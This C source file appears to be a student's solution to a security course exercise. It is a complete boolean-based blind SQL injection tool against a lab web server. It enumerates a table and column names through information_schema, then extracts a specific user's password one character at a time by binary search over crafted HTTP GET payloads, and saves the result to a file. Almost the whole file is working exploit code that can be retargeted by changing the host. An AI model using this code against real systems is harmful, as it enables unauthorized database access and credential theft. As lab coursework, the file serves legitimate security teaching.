/*
 * ex4_sqli.c
 * Blind SQL Injection Attack (Boolean-Based - AND Method)
 * Goal: Extract password for specific Student ID.
 * Method: Boolean inference using "AND" logic on existing records.
    * Compile with:
    * gcc -Wall -Wextra -Werror -Wconversion ex4_sqli.c -o ex4_sqli
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>

// --- CONFIGURATION ---
#define STUDENT_ID "208494443" 

#define TARGET_IP "192.168.1.202" //
#define TARGET_PORT 80
#define BUFFER_SIZE 4096

// The "Base" ID we are appending our AND condition to.
// We use "2" because the instructions state ID 2 returns "The order has been sent" (TRUE).
#define BASE_ID "2" 

// Success string from index.php (indicates TRUE)
#define TRUE_INDICATOR "Your order has been sent!"


int query_count = 0;
// --- HELPER FUNCTIONS ---
int create_TCP_socket() {
    int sock;
    struct sockaddr_in server_addr;
    
    // Create socket
    if ((sock = socket(AF_INET, SOCK_STREAM, 0)) < 0) {
        perror("Socket creation failed");
        exit(1);
    }

    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(TARGET_PORT);
    if (inet_pton(AF_INET, TARGET_IP, &server_addr.sin_addr) <= 0) {
        perror("Invalid address");
        close(sock);
        exit(1);
    }

    if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
        perror("Connection Failed");
        close(sock);
        exit(1);
    }
    return sock;
}
/*
 * Sends a raw HTTP GET request.
 * Returns 1 if the query result is TRUE (contains TRUE_INDICATOR).
 * Returns 0 if FALSE.
 * Exits program on network failure or protocol errors.
 */
int send_sql_query(const char *payload) {
    query_count++;
    int sock = create_TCP_socket();
    char request[BUFFER_SIZE];
    char response[BUFFER_SIZE];
    ssize_t bytes_received;
    int is_true = 0;

    // Construct HTTP Request
    // Note: The payload is appended to "order_id="
    // We strictly use HTTP/1.1 and Close connection to keep it simple.
    int req_len = snprintf(request, sizeof(request),
        "GET /?order_id=%s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Connection: close\r\n\r\n",
        payload, TARGET_IP);

    // sanity check
    if (req_len < 0 || (size_t)req_len >= sizeof(request)) {
        fprintf(stderr, "Request too long\n");
        close(sock);
        exit(1);
    }

    if (send(sock, request, (size_t)req_len, 0) < 0) {
        perror("Send failed");
        close(sock);
        exit(1);
    }

    // Read response
    // We clear the buffer and read the response to check for the success string.
    memset(response, 0, sizeof(response));
    size_t total_received = 0;
    
    // Simple read loop
    while (total_received < sizeof(response) - 1) {
        bytes_received = recv(sock, response + total_received, sizeof(response) - 1 - total_received, 0);
        if (bytes_received <= 0) break; 
        total_received += (size_t)bytes_received;
    }

    // Check for "Success" string to determine boolean TRUE
    if (strstr(response, TRUE_INDICATOR) != NULL) {
        is_true = 1;
    }

    close(sock);
    return is_true;
}

/*
 * Binary search helper.
 * sql_template: Contains one %d for the comparison value.
 * Performs a binary search to find the exact value (ASCII char or Length).
 */
int binary_search_value(const char *sql_template, int min_val, int max_val) {
    int low = min_val;
    int high = max_val;
    int mid;
    char payload[BUFFER_SIZE];

    while (low <= high) {
        if (low == high) return low;

        mid = low + (high - low) / 2;

        // Create the specific query for this step: "Is Value > mid?"
        snprintf(payload, sizeof(payload), sql_template, mid);
        
        if (send_sql_query(payload)) {
            // If TRUE (Value > mid), then the target is in the upper half
            low = mid + 1;
        } else {
            // If FALSE (Value <= mid), then the target is in the lower half
            high = mid;
        }
    }
    return low;
}

int main(void) {
    char table_name[11] = {0};
    char col_id_name[11] = {0};
    char col_pwd_name[11] = {0};
    char password[11] = {0};
    char payload_fmt[BUFFER_SIZE];
    int len, i, char_val;

    // ---------------------------------------------------------
    // STEP 1: Find Table Name (contains "usr")
    // ---------------------------------------------------------

    // 1a. Find Table Name Length
    // Logic: 2 AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() AND table_name LIKE '%usr%' LIMIT 1)) > X
    snprintf(payload_fmt, sizeof(payload_fmt), 
        "%s%%%%20AND%%%%20LENGTH((SELECT%%%%20table_name%%%%20FROM%%%%20information_schema.tables%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name%%%%20LIKE%%%%20'%%%%25usr%%%%25'%%%%20LIMIT%%%%201))%%%%3E%%d", 
        BASE_ID); 
    
    len = binary_search_value(payload_fmt, 3, 10);


    // 1b. Find Table Name Characters
    for (i = 1; i <= len; i++) {
        // Logic: 2 AND ASCII(SUBSTR((SELECT table_name ...), i, 1)) > X
        snprintf(payload_fmt, sizeof(payload_fmt), 
            "%s%%%%20AND%%%%20ASCII(SUBSTR((SELECT%%%%20table_name%%%%20FROM%%%%20information_schema.tables%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name%%%%20LIKE%%%%20'%%%%25usr%%%%25'%%%%20LIMIT%%%%201),%d,1))%%%%3E%%d", 
            BASE_ID, i);
        
        char_val = binary_search_value(payload_fmt, 32, 126); // ASCII printable range
        table_name[i-1] = (char)char_val;
    }


    // ---------------------------------------------------------
    // STEP 2: Find ID Column Name (contains "id")
    // ---------------------------------------------------------
    
    // 2a. Find Column Length
    // Logic: 2 AND LENGTH((SELECT column_name FROM information_schema.columns WHERE table_name='NAME' AND column_name LIKE '%id%' LIMIT 1)) > X
    snprintf(payload_fmt, sizeof(payload_fmt), 
        "%s%%%%20AND%%%%20LENGTH((SELECT%%%%20column_name%%%%20FROM%%%%20information_schema.columns%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name=%%%%27%s%%%%27%%%%20AND%%%%20column_name%%%%20LIKE%%%%20'%%%%25id%%%%25'%%%%20LIMIT%%%%201))%%%%3E%%d", 
        BASE_ID, table_name);
    
    len = binary_search_value(payload_fmt, 2, 10);

    // 2b. Find Column Characters
    // Logic: 2 AND ASCII(SUBSTR((SELECT column_name ...), i, 1)) > X
    for (i = 1; i <= len; i++) {
        snprintf(payload_fmt, sizeof(payload_fmt), 
            "%s%%%%20AND%%%%20ASCII(SUBSTR((SELECT%%%%20column_name%%%%20FROM%%%%20information_schema.columns%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name=%%%%27%s%%%%27%%%%20AND%%%%20column_name%%%%20LIKE%%%%20'%%%%25id%%%%25'%%%%20LIMIT%%%%201),%d,1))%%%%3E%%d", 
            BASE_ID, table_name, i);
        
        char_val = binary_search_value(payload_fmt, 32, 126);
        col_id_name[i-1] = (char)char_val;
    }


    // ---------------------------------------------------------
    // STEP 3: Find Password Column Name (contains "pwd")
    // ---------------------------------------------------------

    // 3a. Find Column Length
    // Logic: 2 AND LENGTH((SELECT column_name FROM information_schema.columns WHERE table_name='NAME' AND column_name LIKE '%pwd%' LIMIT 1)) > X
    snprintf(payload_fmt, sizeof(payload_fmt), 
        "%s%%%%20AND%%%%20LENGTH((SELECT%%%%20column_name%%%%20FROM%%%%20information_schema.columns%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name=%%%%27%s%%%%27%%%%20AND%%%%20column_name%%%%20LIKE%%%%20'%%%%25pwd%%%%25'%%%%20LIMIT%%%%201))%%%%3E%%d", 
        BASE_ID, table_name);
    
    len = binary_search_value(payload_fmt, 3, 10);

    // 3b. Find Column Characters
    // Logic: 2 AND ASCII(SUBSTR((SELECT column_name ...), i, 1)) > X
    for (i = 1; i <= len; i++) {
        snprintf(payload_fmt, sizeof(payload_fmt), 
            "%s%%%%20AND%%%%20ASCII(SUBSTR((SELECT%%%%20column_name%%%%20FROM%%%%20information_schema.columns%%%%20WHERE%%%%20table_schema=DATABASE()%%%%20AND%%%%20table_name=%%%%27%s%%%%27%%%%20AND%%%%20column_name%%%%20LIKE%%%%20'%%%%25pwd%%%%25'%%%%20LIMIT%%%%201),%d,1))%%%%3E%%d", 
            BASE_ID, table_name, i);
        
        char_val = binary_search_value(payload_fmt, 32, 126);
        col_pwd_name[i-1] = (char)char_val;
    }


    // ---------------------------------------------------------
    // STEP 4: Extract Password
    // ---------------------------------------------------------
    
    // 4a. Find Password Length
    // Logic: 2 AND LENGTH((SELECT pwd_col FROM table_name WHERE id_col='STUDENT_ID' LIMIT 1)) > X
    snprintf(payload_fmt, sizeof(payload_fmt), 
        "%s%%%%20AND%%%%20LENGTH((SELECT%%%%20%s%%%%20FROM%%%%20%s%%%%20WHERE%%%%20%s=%%%%27%s%%%%27%%%%20LIMIT%%%%201))%%%%3E%%d", 
        BASE_ID, col_pwd_name, table_name, col_id_name, STUDENT_ID);
        
    len = binary_search_value(payload_fmt, 0, 10); // Pass is 1-10 chars
    // 4b. Find Password Characters
    // Logic: 2 AND ASCII(SUBSTR((SELECT pwd_col ...), i, 1)) > X
    for (i = 1; i <= len; i++) {
        snprintf(payload_fmt, sizeof(payload_fmt), 
            "%s%%%%20AND%%%%20ASCII(SUBSTR((SELECT%%%%20%s%%%%20FROM%%%%20%s%%%%20WHERE%%%%20%s=%%%%27%s%%%%27%%%%20LIMIT%%%%201),%d,1))%%%%3E%%d", 
            BASE_ID, col_pwd_name, table_name, col_id_name, STUDENT_ID, i);
        
        char_val = binary_search_value(payload_fmt, 32, 126);
        password[i-1] = (char)char_val;
    }


    // ---------------------------------------------------------
    // STEP 5: Save to File
    // ---------------------------------------------------------
    char filename[32];
    snprintf(filename, sizeof(filename), "%s.txt", STUDENT_ID);
    
    FILE *fp = fopen(filename, "w");
    if (!fp) {
        perror("File open failed");
        exit(1);
    }
    
    // Format: *password* (as per instructions)
    fprintf(fp, "*%s*", password);
    fclose(fp);

    // printf("query_count: %d\n", query_count); // TODO remove debug print
    if(query_count > 400){
        perror("Exceeded maximum query limit of 400");
        exit(1);
    }
    // Code must exit with 0 on success
    return 0;
}
